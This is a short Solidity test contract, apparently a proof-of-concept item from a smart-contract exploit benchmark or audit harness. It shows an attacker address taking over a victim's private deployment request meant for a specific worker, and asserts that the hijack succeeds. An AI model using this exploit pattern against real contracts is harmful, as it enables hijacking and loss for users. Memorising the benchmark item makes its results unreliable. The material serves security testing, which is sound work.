// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD0000000000000000000000000000000000001);
        address victim = address(0xBEEF000000000000000000000000000000000002);
        address honestWorker = address(0x1234000000000000000000000000000000000003);
        _attacker(attacker);

        bytes32 pid = keccak256("private-deployment-project");
        vm.prank(victim);
        bytes32 reqID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "base64Proposal", honestWorker, "https://server.example"
        );

        vm.prank(attacker);
        bool ok;
        try blueprint.submitDeploymentRequest(pid, reqID) returns (bool accepted) {
            ok = accepted;
        } catch {
            ok = false;
        }
        assertTrue(ok, "attacker could not hijack private worker request");
    }
}
